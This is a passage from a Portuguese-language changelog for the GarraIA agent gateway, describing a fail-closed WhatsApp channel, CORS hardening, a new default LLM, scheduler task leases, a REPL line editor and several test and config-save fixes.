  do supervisor e nao do `ChannelRegistry`, pelo mesmo motivo que os canais
  push da #1079 precisaram de fonte propria.
  O modelo de ameaca deste canal e outro: a mensagem vem de qualquer pessoa que
  conheca o numero pessoal do operador. Tres decisoes saem disso, nenhuma
  configuravel para menos. (1) **Fail-closed de verdade**: o canal tem
  **allowlist propria**, e nao a global da instalacao — entra-se com codigo do
  `/pair` ou pela lista `allow` da config, e portao vazio significa ninguem. A
  allowlist global nao serve aqui porque *todo* canal irmao a preenche sozinho
  por auto-claim do primeiro remetente, o que faria de um estranho que mandou
  "oi" para o numero Cloud um remetente admitido no numero pessoal do operador.
  Como consequencia, `allow` deixou de ser gravado no `allowlist.json` global:
  a config e a fonte de verdade, o que sai do `allow` sai do portao (antes nao
  havia revogacao por config), e um numero liberado aqui nao vira identidade
  valida em Telegram, Discord, Slack, Signal, Matrix ou no `/start`. Pareamento
  vale para a execucao corrente; acesso duravel se declara no `allow`.
  (2) **Ferramentas somente-leitura por padrao**: sessao sem modo escolhido
  resolve para o perfil `search`, e nao para "sem politica", ate o operador
  subir o nivel com `/mode`. Enquanto a #1264 estiver aberta, esse piso **nao
  cobre ferramenta de servidor MCP** (o `ToolGate` deixa passar qualquer
  `servidor__tool` pelo whitelist), entao o canal se recusa a subir se houver
  uma registrada no boot e recusa cada turno cuja entrada encontre uma
  registrada. Nao e invariante continua: entre um turno e o seguinte o
  inventario pode mudar (o monitor de saude do MCP re-sincroniza a cada 30 s),
  e o que o controle entrega e a reducao da janela de minutos para o intervalo
  entre dois turnos. O detector pergunta o MESMO que a escapatoria do
  `ToolGate` pergunta — origem MCP **ou** `__` no nome —, e nao so a origem,
  para que uma ferramenta nativa de nome com `__` nao fure o whitelist sem
  acender nada. (3) **Guard de injecao
  indireta no texto recebido**, aplicado localmente porque a #1243 (que propoe
  generaliza-lo para alem do `web_fetch`) nao mergeou.
  Grupo so responde com opt-in explicito, e mensagem propria (`from_me`) nunca
  gera turno — sem esse filtro o canal responderia as proprias respostas para
  sempre, ja que a conta vinculada e a do operador.
  `garra whatsapp status`, `GET /api/channels` e o check `whatsapp.linked` do
  `GET /api/diagnostics` classificam pela MESMA funcao
  (`whatsapp_linked::health::classify`), com proximo passo acionavel em cada
  modo de falha — "rode `garra whatsapp link`" sem sessao, "rode `npm ci` em
  <dir>" sem dependencias na ponte. Duas fontes divergentes sobre o mesmo canal
  e o defeito que a #1079 ja custou uma vez.
  E o desligamento do gateway **cancela o supervisor**: o `cancelar()` existia,
  estava correto e nao tinha chamador de producao, entao depois do Ctrl+C o
  processo imprimia "shut down gracefully" com a ponte Node viva e turnos de
  agente rodando. A rota "o `Sender` cai junto com o `AppState`" nao existe
  aqui, por um ciclo de `Arc` (o sink do canal detem o estado que detem o
  cancelamento), e por isso o cancelamento e explicito.
  A varredura de PII do canal e a do gateway compartilham **uma** implementacao
  (`whatsapp_linked::log_audit`), e nao duas mantidas iguais por disciplina:
  cada conserto do parser — string crua, literal de char, comentario de bloco,
  macro sem delimitador — chega as duas de uma vez. A regra principal deixou de
  ser "reprove a macro que eu conheco" e passou a ser a allowlist fechada de
  call site do `expose()`, porque e no call site que a protecao de tipo acaba:
  dali em diante o valor e um `&str`, e `let s = blob.expose(); let t = s;
  info!(dado = %t)` nao e alcancado por leitura de macro nenhuma. A lista de
  macros ficou como segunda linha, cobrindo o que a primeira nao cobre (um
  campo `session`/`blob`/`creds`/`qr` que nunca passou por `expose()`).
- **O REPL do `garra chat` ganhou editor de linha: setas, historico e edicao
  (#1297).** Ate aqui o loop lia com `read_line` em modo canonico, e quem
  editava a linha era o driver do terminal — seta para cima imprimia `^[[A`,
  nao havia historico nem edicao no meio da linha. Agora o prompt e um
  `rustyline` (MIT): setas navegam o historico, Home/End/Ctrl+A/Ctrl+E/Ctrl+W
  editam, Ctrl+R busca. O historico vive em memoria durante a sessao e so vai
  ao disco quando a sessao e persistida (`--persist`/`--resume`), respeitando
  o contrato do #1088 de que sem `--persist` nada e escrito; quando gravado,
  mora em `garraia_dir()/history` (nunca `~/.garra`), criado com `0600` no
  Unix porque o que se digita num chat pode ser sensivel; linha comecando com
  espaco fica de fora, como no shell. Falha ao carregar ou gravar e fail-soft
  — vira aviso e a sessao segue sem historico.
  O editor so entra quando stdin, stdout **e** stderr sao terminal. `echo
  pergunta | garra chat`, CI e os testes de integracao continuam no
  `read_line` byte a byte, identico ao de antes; `NO_COLOR` e `TERM=dumb`
  tiram a cor, nao as setas.
  O dono do SIGINT continua sendo um so, o vigia do `run_chat` — o rustyline
  entra com a feature `signal-hook`, que e o que o impede de instalar um
  `sigaction(SIGINT)` proprio a cada `readline` (so SIGWINCH, pelo mesmo
  registro cooperativo que o tokio usa). Em raw mode o Ctrl+C no prompt ocioso
  chega como leitura interrompida em vez de sinal, e o REPL encerra com o
  mesmo 130 de sempre; durante o turno o terminal ja esta em modo canonico e o
  Ctrl+C segue cancelando o turno. Ctrl+D encerra como `/exit`. Um `kill -INT`
  externo recebido com o editor em raw mode vai ao vigia, que devolve os
  atributos do terminal antes de sair, para o shell nao ficar sem eco.

### Changed
- **`z-ai/glm-5.3-flash` via OpenRouter passa a ser o LLM padrao oficial (#1180).**
  A pergunta "qual LLM o Garra usa quando o usuario nao escolhe nada?" tinha
  cinco respostas diferentes conforme a porta de entrada: `garra chat` e o
  wizard diziam `openrouter/auto`, o `garra mcp-server` dizia `openrouter/free`,
  o gateway caia em `openai/gpt-4o` para um bloco `openrouter` sem `model:`
  explicito, e o Garra Desktop nascia em `lmstudio`. Agora ha uma constante
  unica em `garraia_config::defaults` que todas as superficies leem, travada
  por teste (ADR 0022). O local (Ollama, `qwen3.8:latest`) continua inteiro, mas como
  **segunda** opcao: entra em `agent.fallback_providers` e so vira primario
  se o usuario pedir. O wizard passa a destacar "Cloud-first" em vez de
  "Local-first" mesmo em maquina com GPU.
- **`openrouter/auto` e `openrouter/free` deixam de ser padrao em qualquer
  superficie (#1180).** Os dois continuam validos como escolha explicita
  (`--model openrouter/auto`, `model: "openrouter/free"` numa chamada MCP);
  o que muda e que nenhum caminho de codigo os seleciona sozinho. No MCP o
  `openrouter/free` era um guardrail de custo deliberado - um host pode chamar
  `garra_ask` em loop - e essa intencao foi preservada e documentada: o
  flash-tier e barato o bastante para ser o padrao nao-assistido, e
  `GARRAIA_MCP_MODEL_ALLOWLIST` continua sendo o teto duro do operador.
- **ATENCAO, quebra para quem fixou o `GARRAIA_MCP_MODEL_ALLOWLIST` (#1180).**
  Quem seguiu `docs/hermes-integration.md` e exportou
  `GARRAIA_MCP_MODEL_ALLOWLIST=openrouter/free` precisa atualizar o allowlist
  para incluir `z-ai/glm-5.3-flash` (ou remover a variavel). O allowlist e
  avaliado DEPOIS de o default novo ja ter sido aplicado, entao toda chamada
  MCP sem `model` explicito passa a falhar com `invalid_params` ate o
  allowlist ser ajustado. Exemplo:
  `export GARRAIA_MCP_MODEL_ALLOWLIST=z-ai/glm-5.3-flash,openrouter/free`.
  A mensagem do `invalid_params` passa a dizer, quando o modelo rejeitado e
  o default do servidor, que ele e o default (#1180) e como ajustar - em vez
  de deixar o operador conferir o allowlist contra um valor que nunca digitou.
- **`POST /api/providers` do Web Console tambem usa o default do projeto
  (#1180).** O "Save & Activate" numa instalacao limpa manda so a chave, sem
  `model`, e esse caminho do `router.rs` caia num `openai/gpt-4o` hardcoded
  proprio - a sexta resposta, fora do alcance da constante. Agora um `model:`
  ja escrito no bloco `openrouter` do `config.yml` (por chave ou por
  `provider: openrouter`) vence; sem ele, `z-ai/glm-5.3-flash`.
- **O gateway passa a respeitar `agent.default_provider` no boot (#1180).**
  Com mais de um provider em `llm:`, o default efetivo era o primeiro que a
  iteracao do `HashMap` devolvia - ou seja, sorteio a cada boot. Agora o
  provider nomeado em `agent.default_provider` e aplicado explicitamente; um
  nome que nao corresponda a nenhum provider registrado vira aviso no log e
  mantem o que havia, sem derrubar o boot.
- **O autodetect do `garra chat` tenta a nuvem antes do Ollama (#1180).** Sem
  `agent.default_provider` no config, a cadeia legada tentava o Ollama local
  primeiro mesmo com `OPENROUTER_API_KEY` exportada. Agora os provedores de
  nuvem com credencial vem primeiro (Anthropic > OpenAI > OpenRouter) e o
  Ollama e o que sobra quando nenhuma credencial de nuvem existe. Quem contava
  com o Ollama vencendo uma chave de nuvem exportada deve fixar
  `agent.default_provider: ollama` no `config.yml`.
- **O wizard nao preseleciona mais o download local no caminho cloud-first
  (#1180).** Escolhendo "Cloud-first", o confirm de instalar o Ollama nasce em
  "nao" e o seletor de modelo local cai na linha de pular o download - os
  ~18 GB viraram um sim explicito. No caminho "Local-first" nada mudou.
- **ADR 0021 (GarraIA Desktop Control Center) aceito pelo dono (#1181).** A opcao D
  passa de proposta a decisao: crate `garraia-desktop-core` sem Tauri (no CI, com
  testes), casca Tauri fina, abas servidas pela superficie `/api/*` do gateway (as
  mutantes ja cobertas pela guarda anti-CSRF do #1182) e aba Agents como cliente do
  AgentDeck. Os milestones do epico podem comecar, na ordem core -> CLI -> casca ->
  abas. Ficam pendentes, como o ADR previa, o gatilho S1 do ADR 0007 (framework de
  UI, no inicio do M2) e o desenho da dependencia do AgentDeck (M3).
- **Decisoes de produto do threat model fechadas pelo dono (#1182, #1191).** O
  pareamento continua global por instalacao (um codigo do `/pair` vale em qualquer
  canal habilitado; o `channel_id` do `PairingManager` e informativo), o codigo fica
  em 6 digitos (com 20 palpites por ciclo a chance de acerto e 2e-5, e o codigo e
  ditado por voz), os limites de tentativa ficam fixos (5 por usuario / 15 min / 20
  globais) e alcancar o console por nome DNS segue exigindo `gateway.allowed_origins`.
  Tudo registrado nas secoes 5.10 e 5.11 de `docs/security/threat-model.md`.
- **`gateway.allowed_origins` vazio passa a significar "nenhuma origem cross-origin" (#1182).**
  Antes significava allow-all. Quebra conhecida e deliberada de um perfil: alcancar o
  Web Console por **nome DNS** — reverse proxy com dominio proprio, mDNS (`nas.local`),
  Tailscale MagicDNS, nome de servico Docker/Compose, ingress — **sem** listar esse nome
  em `allowed_origins` passa a receber `403` nos `POST`/`PATCH`/`DELETE` vindos do
  navegador e no handshake do chat (`/ws`), porque o nome nao atravessa a ancora
  anti-DNS-rebinding (no reverse proxy, alem disso, o proxy termina TLS e o gateway por
  baixo fala `http`, entao o esquema da origem nao bate). A correcao e de uma linha de
  config: liste a origem em `gateway.allowed_origins` (`https://garraia.seudominio.com`,
  `http://nas.local:3888`) — uma origem declarada ali e aceita como tal, incluindo o
  esquema, e destrava CORS, guarda e WebSocket de uma vez. Acesso por IP ou `localhost`
  nao precisa de nada. Ver `docs/hardening-gateway.md`. O perfil default (loopback, sem
  chave), que e a esmagadora maioria das instalacoes, nao muda.
- **O auto-router de modo passa a valer em todos os pontos de entrada
  (#1223).** O roteador do GAR-227 — heuristica primeiro, LLM curto depois —
  ja existia e funcionava, mas estava ligado em um lugar so: o shim OpenAI do
  gateway. `garra chat`, `POST /api/chat`, o WebSocket do webchat, o app mobile
  e os treze canais (Telegram, Discord, Slack, WhatsApp, Signal, Matrix,
  iMessage, IRC, Line, Google Chat, Teams, OpenClaw) nunca classificavam nada:
  a sessao sem modo escolhido seguia sem modo, e o trabalho do roteador so
  aparecia para quem entrava pela porta que quase ninguem usa.
  A classificacao passou para um unico ponto de estrangulamento,
  `AppState::exec_context_for_msg`, que so age quando as tres condicoes valem
  ao mesmo tempo: a sessao nao tem modo escolhido, a flag
  `agent.auto_router_llm_enabled` esta ligada, e ha texto de mensagem. O
  `exec_context_for` antigo continua existindo e delega com `text: None`, entao
  os caminhos sem mensagem disponivel (a2a, entre outros) nao mudam.
  O contrato do GAR-227 fica intacto no ponto que mais importa: o modo deduzido
  e persistido com `set_agent_mode_auto`, aparece no `/mode` e **nao** liga a
  ToolPolicy do #988. Deduzir nao e consentir — um modo que o sistema adivinhou
  nao concede tool nenhuma que o usuario nao tenha concedido.
  Com a flag desligada, que segue sendo o default, o comportamento e byte a
  byte o de antes; ha teste de regressao afirmando exatamente isso.
- As quatro copias do loop de turno do `AgentRuntime` agora despacham tools
  por uma unica funcao (`dispatch_tool_call`): orcamento, deteccao de loop,
  gate do modo (#988), eventos de ciclo de vida, timeout e pausa de
  confirmacao vivem num lugar so (#1226, slice S-A).
- **`DbRunLedger` passa a aceitar o `Arc<tokio::sync::Mutex<SessionStore>>` que o
  gateway ja guarda (#1227).** O adapter do ledger de runs exigia
  `std::sync::Mutex`, enquanto o `AppState` do gateway guarda o `SessionStore`
  atras do mutex do tokio - tipos incompativeis, entao o wiring era impossivel
  sem um segundo store so para o ledger. O trait `RunLedger` vira `async` (via
  `async_trait`, a mesma excecao documentada de `garraia_storage::ObjectStore`:
  e consumido como `dyn`), `NoopLedger` e `DbRunLedger` acompanham, e
  `SubAgentConfig` ganha `session_id` (builder `with_session_id`), que o
  `spawn_agent` repassa ao `on_start` - antes o run nascia sempre com
  `session_id = NULL`. Continua sem chamador de producao: o adapter agora e
  utilizavel, mas nenhum caminho do gateway/CLI constroi um `AgentCoordinator`,
  e o wiring na subida segue sendo a #1227.
- A rustdoc do `RunLedger`/`DbRunLedger` nao afirma mais que o gateway/CLI
  injetam o adapter: o wiring de producao (subida chamando
  `mark_interrupted_runs`, scheduler gravando run) e a #1227 e ainda nao
  existe. O fragmento da #1224 ja dizia a verdade; os doc comments agora
  dizem a mesma coisa.
- **Scheduler reivindica tarefas sob lease; re-poll apos queda e explicito e
  logado (#1227 slice 2).** O `run_scheduler` lia as tarefas vencidas com um
  `SELECT` puro e so mudava o status ao terminar — uma queda no meio do turno
  deixava a linha `pending`, e o tick seguinte (60 s) reexecutava a mesma
  tarefa EM SILENCIO, com mensagem de sistema duplicada no canal. Agora o
  tick passa por `claim_due_tasks`: numa transacao `BEGIN IMMEDIATE`, cada
  tarefa vencida vira `status = 'running'` com `lease_until = now + 600 s` e
  `leased_by = <uuid do processo>`, e so as linhas que ESTE chamador de fato
  virou (`UPDATE ... WHERE status = 'pending'`, contando `changes()`) sao
  devolvidas — dois schedulers sobre o mesmo arquivo nunca levam a mesma
  tarefa. `recover_expired_leases` devolve a `pending` toda tarefa `running`
  cuja lease passou (ou que ficou `running` sem lease) e a DEVOLVE ao
  chamador; `log_recovered_leases` grava `warn!` com id, `attempts` e
  `execute_at` — nunca `payload` (PII) — e roda na subida do gateway, ao lado
  de `log_interrupted_runs`, e no inicio de cada tick. Os terminais
  (`complete_task`, `fail_task`, `retry_or_fail_task`, `complete_recurring_run`)
  limpam a lease; o retry e o pulo de ocorrencia recorrente tambem devolvem o
  status a `pending`, o que antes nao precisavam fazer. Migration forward-only
  no `run_migrations` do `SessionStore`: colunas `lease_until TEXT` e
  `leased_by TEXT` em `scheduled_tasks`, com `ALTER TABLE` guardado por
  `pragma_table_info` (falha real sobe como erro em vez de virar coluna
  ausente), mais indice parcial `idx_tasks_lease`. `poll_due_tasks` continua
  existindo como leitura pura, documentado como tal. Teste de varredura fixa
  que `run_scheduler` usa `claim_due_tasks` e nao `poll_due_tasks`, e que a
  recuperacao roda nos dois lugares.
- **Todas as crates do workspace passam a declarar a MSRV (#1228).** Apenas 3
  das 23 crates herdavam `rust-version` do `[workspace.package]`; nas outras 20
  o cargo nao tinha como recusar um toolchain velho, e o erro so aparecia no
  meio da compilacao, atribuido a uma crate qualquer. Agora `garraia-glob`,
  `garraia-runtime` e `garraia-tools` trazem `rust-version = "1.95"` literal
  (elas ainda nao herdam nada do workspace: tem `version` e `edition`
  proprios, e migrar a heranca inteira mudaria os dois junto) e as demais usam
  `rust-version.workspace = true`. Nao ha `rust-toolchain.toml` de proposito:
  o CI roda lint e teste em `stable` e so o job de MSRV roda `cargo check` no
  piso, entao pinar 1.95 na arvore deixaria o `cargo clippy` local vermelho
  numa `main` verde.
- **O formato dos fragmentos de `changelog.d/` virou gate de CI (#1228).** O
  `assemble.py --check` existia desde sempre e so rodava se alguem lembrasse;
  uma auditoria achou 4 de 6 PRs abertas sem fragmento nenhum. Como as notas
  de release saem do `CHANGELOG.md` e nao da lista de commits, o silencio so
  aparecia no dia da release. O job novo tambem roda os testes do proprio
  `assemble.py` e dos parsers do quality ratchet — em invocacoes separadas,
  porque as duas suites trazem um pacote `tests` homonimo e uma chamada unica
  quebra na coleta. A checagem de *presenca* de fragmento fica para uma fatia
  propria, que precisa de label de escape e de periodo em observacao.
- **O roster no `.claude/agents/team-coordinator.md` estava defasado (#1228).**
  A tabela listava deepseek, glm e gpt e afirmava que a independencia de
  julgamento vinha de o Reviewer usar um modelo diferente do Implementer. O
  roster e Claude desde 2026-09-14 e a independencia vem do contexto separado
  (agente, prompt e worktree distintos, com o Reviewer lendo o diff e nunca o
  relatorio do Implementer) — como `skills/assemble-team.md` e o `CLAUDE.md` ja
  diziam. As duas skills de orquestracao ganharam uma secao de pre-requisitos
  dizendo que sem ferramenta de spawn de subagente o R4 nao e mergeavel por
  construcao, e o que fazer nesse caso.
- **Quem muta a arvore trabalha em worktree propria (#1228).** `code-reviewer` e
  `test-engineer` passam a dizer isso explicitamente. Uma mutacao aplicada e
  restaurada numa worktree compartilhada apareceu, para o Implementer que
  trabalhava nela, como edicao nao-commitada desativando a maquina de estados:
  ele parou, reverteu para a versao auditada e reportou — comportamento certo,
  arranjo errado. Junto, `assemble-team.md` ganha o gate que faltava em R4: o
  `security-auditor` pede o controle e o `code-reviewer` **muta o controle**,
  provando que sua remocao fica vermelha. O caso que motivou: uma auditoria R4
  exigiu `env_clear()` no spawn do filho e a allowlist de ambiente, os dois
  foram aplicados, e apagar o `env_clear()` depois deixava 93 de 93 testes
  verdes — o teste afirmava o conteudo de duas constantes, nunca que o
  ambiente era limpo.
- **O comentario do Quality Ratchet passa a dizer o que mudou NESTA PR, nao so
  vs baseline (#1254).** Como o comparador so olhava `.quality/baseline.json`
  (congelado em 2026-05-05), toda PR recebia o mesmo texto — a #1235 foi
  acusada de `files_over_700` 34 → 36 sem ter tocado em nada. `compare.py`
  ganha `--base <merge-base-metrics.json>`: com ele cada linha da tabela traz a
  coluna `Δ nesta PR` (current menos merge-base) e o relatorio abre com o
  veredito `Sem regressao nova nesta PR` ou `REGRESSAO NOVA nesta PR: <metrica>
  <delta>`, listando so o que piorou dentro da propria PR; a comparacao contra
  o baseline continua, rotulada `vs baseline (<data>) — ver #1254`, e cada
  regressao dela diz se e nova, pre-existente no merge-base ou nao mensuravel
  la (metrica nao coletada no base — a cobertura no CI, cujo `lcov.info` so
  existe no checkout da PR); nesse terceiro caso o veredito e ⚠️, nao ✅,
  porque o relatorio nao afirma pre-existencia do que nunca mediu. O
  `quality-ratchet.yml` coleta as metricas do `pull_request.base.sha` num
  worktree separado (`GARRAIA_REPO_ROOT=/tmp/base`, com os parsers da propria
  PR) e passa `--base` so em `pull_request`; em `push` para `main` o relatorio
  e byte-identico ao de antes. Exit code nao muda: `report-only` segue sempre 0
  e `enforce` segue decidido so pelo baseline. Quando `frozenAt` do baseline
  esta a mais de 90 dias de `collected_at` do current — calculo sobre os dois
  campos, sem relogio, deterministico — entra a linha WARN `baseline_age_days`
  apontando a #1254. O `baseline.json` nao foi tocado: re-baseline continua
  sendo decisao do dono.
- A documentacao descreve a precedencia real do bind do gateway: `--host`/
  `--port` explicitos > `HOST`/`PORT` de ambiente > defaults `127.0.0.1:3888`,
  e as chaves `gateway.host`/`gateway.port` do arquivo de config NAO alimentam
  o `garra start` (medido na v0.4.2). `docs/auth-config.md` ganhou a secao 5.1
  com a cadeia e as consequencias para `config check`; os trechos de
  `docs/installation.md` e `docs/deployment-runpod.md` que tratavam o valor do
  arquivo como governante do bind foram corrigidos (#1261).

### Deprecated
- **`ToolRegistry::execute_program` (`garraia-tools`) marcada `#[deprecated]`
  (#1226).** A funcao entrou pela #1224 como primeiro passo do Code Mode, mas
  ficou onde o runtime nao alcanca: `garraia-tools` nao e dependencia do
  `AgentRuntime`, a funcao nao consulta o `ToolGate` dos modos e nao tem
  nenhum chamador fora dos proprios testes da crate. Deixa-la publica sem
  aviso convidava alguem a liga-la ao loop por fora do gate — exatamente o
  caminho que a #1226 quer fechar. O atributo (`since = "0.4.3"`, a versao do
  trem GarraIA, nao a da crate) aponta para a substituta: a `tool_program`
  intrinseca do `AgentRuntime`, com gate por passo, que e a #1226 S-B. Nada
  foi removido nesta fatia; os testes seguem exercitando a funcao sob
  `#[allow(deprecated)]`.

### Fixed
- **Stream que quebra no meio agora refaz o turno em vez de matar ele (#1176).**
  `stream read error: error decoding response body` (upstream de provider free
  cortando o corpo, rede movel) matava o turno de primeira: sem retry, sem
  fallback, so a mensagem de erro no canal. Quando nada tinha ido ao sink
  ainda, o turno agora refaz uma vez pelo caminho batch (mesmo redo do
  #1048), que tem retry/fallback de verdade. Com texto ja entregue ao
  usuario, o erro original continua chegando — reenviar duplicaria o que ja
  apareceu no canal.
- **Garra Mobile deixa o icone padrao do template Flutter e passa a usar a
  marca do app, o lobo neon (#1177).** O APK era instalado com o logotipo do
  Flutter porque os `mipmap-*/ic_launcher.png` nunca tinham sido trocados.
  Agora o launcher mostra o mesmo WolfMark do header da home e da splash
  (`lib/widgets/brand/wolf_mark.dart`) como icone adaptativo (API 26+, fundo
  `garra_icon_bg` + frente dentro da zona segura de 66 dp), com camada
  monochrome para os themed icons do Android 13+, `roundIcon` e PNGs legados
  para API < 26 em todas as densidades. Os assets sao gerados por
  `apps/garraia-mobile/tool/gen_launcher_icons.py`, que reproduz a geometria
  do `_WolfPainter` de forma deterministica — rodar o script de novo nao
  produz diff. O papagaio de `assets/logo.png` continua sendo a marca do CLI,
  do desktop e do site.
- **`/pair` volta a funcionar — em todos os 11 canais, nao so no Telegram
  (#1189).** O comando gerava o codigo de 6 digitos em `state.pairing`, mas
  cada bootstrap de canal montava um `PairingManager` proprio, e era nessa
  instancia local que o handler de mensagens chamava `claim()`. A tabela
  local estava sempre vazia: o `claim()` devolvia `None`, o usuario caia em
  `telegram: unauthorized user ...` e a mensagem era descartada, mesmo com o
  codigo enviado dentro da janela de 5 minutos. O mesmo copy-paste duplicava
  a `Allowlist`: duas instancias liam o MESMO `allowlist.json` e ambas
  gravavam nele em `add()`/`claim_owner()`, entao uma sobrescrevia o owner ou
  o usuario recem-pareado da outra — perda de escrita silenciosa em disco.
  Agora os dois gates saem de um unico lugar, `channel_gates(state)`, que
  entrega as instancias do `AppState` compartilhadas por `/pair`, pelo
  handler de mensagens e pelo handler de voz. Telegram, Slack, Discord,
  WhatsApp, Signal, Matrix, IRC, LINE, Teams, Google Chat e iMessage estavam
  afetados pela duplicacao da allowlist; o `/pair` sem efeito era o do
  Telegram (o unico que passa pelo `commands.rs`) — no Discord, cujo `/pair`
  local gerava e resgatava na mesma instancia, o pareamento ja funcionava, e
  os outros nove canais nunca puderam emitir `/pair`. Mudanca de
  comportamento a registrar: com um `PairingManager` so por processo, um
  codigo gerado pelo `/pair` passa a ser resgatavel em **qualquer** canal
  habilitado (coerente com a allowlist global, que sempre foi um
  `allowlist.json` so); a protecao contra forca bruta no `claim()` e o aviso
  de queima ao dono estao no #1191.
- **Testes de PDF do `garraia-media` voltam a rodar (#1208).** Cinco testes
  estavam `#[ignore]`d desde 2026-04-15, atribuidos a "lopdf version drift".
  A causa era outra: a fixture `create_test_pdf` escrevia bytes de PDF na mao
  com offsets de `xref` errados, e esses bytes nao carregam em nenhuma versao
  do lopdf. Toda fixture passa a sair do writer do proprio lopdf, que ja era
  usado pelo teste de smoke. `test_extract_page_range_invalid` passava **pelo
  motivo errado** — como a fixture nao carregava, o erro vinha do
  `Document::load` e a validacao de faixa nunca era alcancada — e agora
  exercita a validacao de verdade. A assercao tautologica de
  `test_extract_metadata` (`title.is_none() || title.is_some()`) deu lugar a
  duas assercoes reais, incluindo a primeira cobertura de um PDF com `/Info`
  preenchido. De 16 passed / 6 ignored para 22 passed / 1 ignored.
- **Deteccao de formato de imagem por magic bytes volta a ser testada (#1209).**
  `test_detect_format_from_bytes` estava `#[ignore]`d desde 2026-04-15,
  atribuido a drift do crate `image`. A funcao nem usa esse crate: e comparacao
  de magic bytes pura, com um piso de 12 bytes que existe porque o ramo do WEBP
  le `data[8..12]`. As fixtures do teste tinham 8 e 4 bytes, caiam no piso e
  voltavam "unknown". Com cabecalhos reais de 12 bytes o teste volta a rodar, e
  os ramos GIF, WEBP e BMP — que nunca tiveram cobertura — passam a ser
  exercitados, junto com o caso RIFF/WAVE, que e a unica condicao composta da
  funcao. Um teste novo fixa o piso de 12 bytes como comportamento deliberado.
  O codigo de producao nao muda.
- **O contexto de projeto do `garra chat` para de gastar prompt com `target/` e
  passa a dizer que projeto e em que ramo (#1219).** O `scan_directory_context`
  listava qualquer entrada do topo do diretorio, entao `target/`,
  `node_modules/` e `dist/` entravam no system prompt de todo turno — tokens
  pagos para informar ao modelo que o projeto tem um diretorio de build. Pior
  que o desperdicio era o que faltava: o resumo nao dizia **qual** projeto era
  (so marcadores genericos tipo "Rust project") nem **em que ramo** o agente
  estava, embora o painel `/contexto` ja mostrasse o ramo na tela ao lado.
  Agora doze diretorios de build e dependencia sao filtrados da listagem, o
  nome do projeto sai do primeiro heading do `README.md` e o ramo vem do mesmo
  `ui::git_branch` que o painel `/contexto` usa — leitura direta de `HEAD`, sem
  spawnar `git` e sem varrer a arvore, entao worktree e submodulo continuam
  resolvendo certo. O filtro so descarta o que e **diretorio**: um arquivo
  chamado `build` ou `coverage` segue aparecendo, que e o caso em que o nome
  carrega informacao de verdade.
  A composicao do resumo passou a ser por partes juntadas com `|`, porque com
  quatro campos opcionais a concatenacao antiga deixava separador orfao toda
  vez que um deles vinha vazio.
- **Suite de integracao S3 volta a exercitar um MinIO de verdade (#1230).**
  Os 8 testes de `crates/garraia-storage/tests/s3_integration.rs` fechavam
  verdes em milissegundos sem asserir nada: `minio/minio`, a imagem que
  `testcontainers-modules` 0.15 fixa, foi removida do Docker Hub por inteiro
  (o registry responde "object not found" para o repositorio, nao so para a
  tag), entao `start_minio()` sempre caia no branch de skip silencioso. O
  teste agora aponta para `quay.io/minio/minio` na mesma tag
  (`RELEASE.2025-02-28T09-55-16Z`) via `ImageExt::with_name`/`with_tag` —
  mesma imagem, mesmo conteudo, so troca o registry. O step `storage-s3` do
  CI liga `GARRAIA_REQUIRE_DOCKER=1`, que o teste ja honrava: dali em diante
  um verde nesse step so acontece se o container realmente subir e o
  round-trip rodar contra ele.
- **MCP: referencias `vault:` no `env` de servidores do config.yml/mcp.json
  nao eram resolvidas no boot** (#1237). A resolucao de `vault:` vivia so no
  registry (`McpPersistenceService::load_registry`, GAR-291), e o caminho de
  boot (`ConfigLoader::merged_mcp_config` -> `build_mcp_tools`) copiava o
  mapa `env` como estava: o filho recebia a string literal como valor da
  variavel — o operador acreditava que o segredo estava cifrado, e o
  servidor falhava de forma enganosa. Agora o boot resolve com o MESMO
  helper do registry (`resolver_env_com_vault`), e a politica e **fail-
  closed**: referencia que nao resolve (cofre ausente, `GARRAIA_VAULT_`
  `PASSPHRASE` sem set, chave inexistente) impede o servidor de subir, com
  aviso nomeando servidor e chave, nunca o valor — sem pending de proposito,
  porque o pending guardaria o env literal e um retry bem-sucedido entregaria
  a string crua ao filho. O `garra config check` passa a avisar quando ha
  `vault:` no `env` de um servidor MCP com o cofre indisponivel (config
  mergeada: config.yml + mcp.json). Docs voltam a recomendar `vault:` no
  `env` (`mcp-capacidades`, `config.basic.yml`, threat-model E). Teste de
  integracao com o fixture `--expose-env` prova o valor resolvido chegando
  ao filho e o servidor bloqueado sem valor no texto; a mutacao desligando
  a resolucao derruba o teste.
- **`ConfigLoader::save` passou a ser atomica, e um `config.yml` vazio deixou de
  virar defaults (#1238).** A escrita era `std::fs::write` — truncate-then-write
  — com o aperto de permissao (`0600`) rodando **depois**: havia uma janela em
  que `llm.*.api_key` e `gateway.api_key` estavam no disco sob o modo do umask,
  e uma queda no meio deixava o arquivo pela metade ou vazio. Agora e tmp no
  mesmo diretorio, nascido `0600` via `OpenOptionsExt::mode`, `sync_all`,
  `rename` e `fsync` do diretorio — o mesmo padrao que o store de sessao do
  `whatsapp_linked` ja usava, ate no nome do temporario. Ele nao e mais
  `.config.yml.tmp`: com dois escritores (ver abaixo) os dois calculavam o
  MESMO caminho e o abriam com `O_TRUNC`, de modo que a construcao vendida
  como conserto anti-corrida tinha uma corrida propria — tmp com fragmentos
  dos dois, renomeado por cima da config. Agora o sufixo e aleatorio e a
  abertura e `create_new`, que tambem recusa seguir symlink plantado no
  caminho. E o temporario e apagado em qualquer falha a partir do
  ponto em que ele e **nosso** — e so a partir dali: apagar um temporario que
  o `create_new` acabou de recusar destruiria o arquivo do outro escritor,
  que e exatamente o que o `create_new` existe para evitar.
  O par disso: `ConfigLoader::load` **recusa** um `config.yml` sem conteudo —
  em branco, ou so com comentarios — em vez de devolver `AppConfig::default()`
  com sucesso. Era o pior dos tres estados —
  o gate de credencial do gateway desaparecia em silencio e o `save()` seguinte
  gravava os defaults por cima da config do usuario.
  A janela deixou de ser teorica nesta fatia: alem da CLI (`garra whatsapp
  link`/`logout`), o gateway passou a chamar `set_channel_enabled` sozinho
  quando o servidor invalida a sessao — dois escritores, sem lock.
- **`garra whatsapp link` e `garra whatsapp cloud` num pipe deixam de devolver
  o comando que voce acabou de rodar (#1238).** Sem terminal, os tres comandos
  imprimiam o MESMO texto, byte a byte — e esse texto termina mandando rodar
  `garra whatsapp link`. Medido no binario: o `diff` entre as saidas de
  `whatsapp`, `whatsapp link` e `whatsapp cloud` era vazio, e os tres saiam 0.
  Quem conecta um GarraIA headless com `ssh servidor 'garra whatsapp link'`
  caia num ciclo fechado: sem QR, sem erro, e com um exit code afirmando que
  tinha dado certo. Agora quem JA escolheu o fluxo recebe o motivo (o QR se le
